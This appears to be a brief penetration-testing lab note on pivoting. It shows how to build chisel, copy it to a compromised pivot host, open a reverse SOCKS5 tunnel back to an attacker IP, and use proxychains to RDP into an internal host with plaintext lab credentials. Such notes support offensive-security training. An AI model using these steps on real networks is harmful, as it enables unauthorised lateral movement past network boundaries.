


# Building
```shell-session
git clone https://github.com/jpillora/chisel.git
cd chisel
go build
```


# Creating The Tunnel
Transfer the chisel binary to the pivot host:
```shell-session
scp chisel ubuntu@10.129.202.64:~/
```
Start the chisel server on port 1234 with SOCKS5 on the attack host:
```shell-session
sudo ./chisel server --reverse -v -p 1234 --socks5
```
Then run it on the pivot host supplying the attack box IP and the option `R:socks`:
```shell-session
./chisel client -v 10.10.14.17:1234 R:socks
```
Configure proxychains to forward to the port that chisel listens on (in this case 1080):
```shell-session
socks5 127.0.0.1 1080
```
# Using Tools
You may now use any tool with proxychains:
```shell-session
proxychains xfreerdp /v:172.16.5.19 /u:victor /p:pass@123
```

